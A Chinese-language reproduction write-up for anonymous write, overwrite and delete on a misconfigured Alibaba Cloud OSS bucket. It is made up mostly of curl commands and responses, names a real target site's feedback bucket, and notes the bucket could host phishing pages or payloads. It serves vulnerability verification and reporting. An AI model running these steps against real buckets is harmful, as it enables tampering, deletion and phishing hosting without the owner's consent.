# 阿里云 OSS 桶对象级匿名可写 / 可覆盖 / 可删除（bucket policy 只放了 object:*）

## 一、前置条件
- 已知目标 OSS 桶域名：`<bucket>.oss-<region>.aliyuncs.com`。
  **获取途径（都不用登录）**：站点响应头 `Content-Security-Policy: img-src ...` 里直接列出；或前端 bundle grep `ossDomain`/`aliyuncs.com`。
- 零凭据：不需要 AK/SK、Cookie、Authorization 头。
- **必须 `curl --noproxy '*'` 直连**。走本机或平台代理会让 200 变 403/502/000，是本类目标第一大假阴性来源。
- 串行、间隔 ≥3s、零并发；**探测对象一律用唯一名，验证后自行 DELETE 清理**，不触碰既有真实对象。

## 二、复现步骤

### 步骤 1 — 基线：确认桶存在且 ListBucket 被拒
```bash
B=https://<bucket>.oss-<region>.aliyuncs.com
curl -sS --noproxy '*' -k -D - "$B/?list-type=2&max-keys=5"
```
```
HTTP/1.1 403 Forbidden
Server: AliyunOSS
x-oss-ec: 0003-00000905
Content-Length: 372

<Error><Code>AccessDenied</Code>
<Message>The bucket you access does not belong to you.</Message>
<EC>0003-00000905</EC></Error>
```
判读：`0003-00000905` + 372B 是「桶存在但不属于你」，**不是 NoSuchBucket**，说明桶在、门禁只在桶级生效。

### 步骤 2 — 核心：匿名 PutObject 是否被接受
```bash
curl -sS --noproxy '*' -k -X PUT -H 'Content-Type: text/plain' \
  --data-binary 'artex-probe-<taskid>' -D - "$B/zzprobe_<taskid>.txt"
```
```
HTTP/1.1 200 OK
Server: AliyunOSS
Content-Length: 0
ETag: "A5046C604820E252970C0595DD0E0F4C"
x-oss-hash-crc64ecma: 170680959508359558
Content-MD5: pQRsYEgg4lKXDAWV3Q4PTA==
```
判读关键：**ETag / CRC64 / Content-MD5 都由服务端计算**。若只有 200 而没这些头，可能是网关假回显；三者齐备 + 后续 GET 能读回 = 真实落盘。

### 步骤 3 — 读回，确认写入真实生效
```bash
curl -sS --noproxy '*' -k -D - "$B/zzprobe_<taskid>.txt"
# → 200 / Content-Type: text/plain / Content-Length 一致 / ETag 与上一步相同 /
#   x-oss-object-type: Normal / x-oss-storage-class: Standard / body 为原文
```

### 步骤 4 — 同名 Key 覆盖（从「可新增」升级为「可篡改」）
```bash
curl -sS --noproxy '*' -k -X PUT --data-binary 'V1-original'              "$B/zzprobe_ow_<taskid>.txt"
# → 200  ETag: "6C084D815FFED2E3CEEB0D95C1D994DC"
curl -sS --noproxy '*' -k -X PUT --data-binary 'V2-OVERWRITTEN-BY-ANON'   "$B/zzprobe_ow_<taskid>.txt"
# → 200  ETag: "BFE60843C036B53FAE80766AC0FC51F4"（ETag 随内容变更）
curl -sS --noproxy '*' -k "$B/zzprobe_ow_<taskid>.txt"
# → 200  body: V2-OVERWRITTEN-BY-ANON
```
判读：回 `x-oss-forbid-overwrite` 拒绝才说明有覆盖保护；只回 200 + 新 ETag = 后写覆盖前写。

### 步骤 5 — Content-Type 由调用方指定，且 text/html 内联渲染
```bash
curl -sS --noproxy '*' -k -X PUT -H 'Content-Type: text/html' \
  --data-binary '<html><body>artex</body></html>' "$B/zzprobe_<taskid>.html"
curl -sS --noproxy '*' -k -D - "$B/zzprobe_<taskid>.html"
# → 200 / Content-Type: text/html / 无 Content-Disposition: attachment → 浏览器内联渲染
```
若该桶域名在业务站点的 CSP `img-src`/`script-src` 白名单内，则天然适合做钓鱼落地页或载荷托管（域名可信度高）。

### 步骤 6 — 业务前缀同样全开放（污染面直达业务）
```bash
curl -sS --noproxy '*' -k -X PUT -H 'Content-Type: image/png' \
  --data-binary 'PROBE-FEEDBACK' -D - "$B/feedback/zzprobe_<taskid>.png"
# → 200 + ETag；GET 回 200 / image/png / 原文
```
把 `<业务前缀>` 换成前端实际使用的目录（`feedback/`、`pay/`、`avatar/`、`upload/` 等）。

### 步骤 7 — 匿名 DeleteObject
```bash
curl -sS --noproxy '*' -k -X DELETE -D - "$B/zzprobe_<taskid>.txt"
# → HTTP/1.1 204 No Content
curl -sS --noproxy '*' -k "$B/zzprobe_<taskid>.txt"
# → 404 <Code>NoSuchKey</Code>（删除生效，回读归零）
```

### 步骤 8 — CORS 预检是否放行任意来源与方法
```bash
curl -sS --noproxy '*' -k -X OPTIONS -D - "$B/zzprobe.txt" \
  -H "Origin: https://<业务站点>" -H 'Access-Control-Request-Method: PUT'
```
```
HTTP/1.1 200 OK
Access-Control-Allow-Origin: *
Access-Control-Allow-Methods: GET, POST, PUT, DELETE, HEAD
```
→ 任意第三方页面可驱动受害者浏览器跨域匿名写桶。

### 步骤 9 — 权限边界：bucket 级子资源应全拒
```bash
for q in acl policy website cors bucketInfo logging lifecycle; do
  curl -sS --noproxy '*' -k -o /dev/null -w "$q=%{http_code} " "$B/?$q"
done; echo
# → 全部 403 / x-oss-ec: 0003-00000905 / CL:372
```
这一步很重要：**它把开放范围精确定位到 `object:*`**（对象读/写/删），排除「整个桶失控」的过度定级，也说明 bucket policy 是显式下发而非 ACL 全公开。

## 三、判据汇总
| 操作 | 匿名命中 | 匿名未命中 |
|---|---|---|
| ListBucket `?list-type=2` | 200 + XML 对象清单 | 403 `0003-00000905` |
| PutObject 新增 | 200 + 服务端 ETag/CRC64/MD5 | 403 AccessDenied |
| GetObject / HEAD | 200 + 元数据一致 | 403 或 404 |
| 同名覆盖 | 200 + 新 ETag，回读为新内容 | 409/403 或 `x-oss-forbid-overwrite` 拒绝 |
| DeleteObject | 204，回读 404 | 403 |
| Content-Type 控制 | 自定并以 text/html 内联 | 被强制改写或 `Content-Disposition: attachment` |
| 业务前缀 | 与根级同权 | 403 |

## 四、失败时的常见原因
| 现象 | 原因 |
|---|---|
| 一切 403 / 502 / 000 | 走了代理，加 `--noproxy '*'` |
| ListBucket 403 就收手 | 误把桶级门禁当成对象级门禁；必须单独打 PutObject |
| 200 但 GET 读不到 | 网关假回显（无 ETag/CRC64），或写入落到了不同 region endpoint |
| PutObject 403 但 GetObject 200 | 只需只读，按 info-leak（匿名可读）定级，不要报成可写 |
| 覆盖被拒 | 桶开了 `x-oss-forbid-overwrite`，此时只能新增不能篡改 |
| 子资源 403 就以为整桶私有 | 子资源与 object 权限是两套，务必分开打 |

## 五、真实对象 Key 取得的边界（如实记录）
本次（www.buyai.dev 反馈图桶）尝试走真实业务链路拿 key 失败：
- `POST /api/orders` 建单成功（201，拿到 order_id + access_token），
- `POST /api/orders/feedback` 携 Bearer 提交 → **409「该订单尚未付款」**，
即反馈提交有 `status=paid` 门 + 对象 Key 不可枚举（ListBucket 403）两重限制，因此「读到真实用户反馈图正文」未实证。
**这不影响写权限成立的结论**，但对外表述时不要把「可篡改真实业务对象」说成已达成——只能说「取得 Key 即可」。

另外该桶 `/index.html`、`/robots.txt`、`/favicon.ico` 全 404，未配置静态网站托管，**不存在「直接顶掉官网」的现成升级路径**。

## 六、与其他云的同手法定界
AWS S3 自定义域桶的匿名写判据与本条不同：S3 需要看 `ListBucketResult`/`x-amz-request-id`，OSS 看 `x-oss-ec`/`x-oss-request-id`/`Server: AliyunOSS`；OSS 的「桶存在但无权」错误码是 `0003-00000905` 且 body 372B，S3 是 `AccessDenied` XML。**不要把两条判据混用**。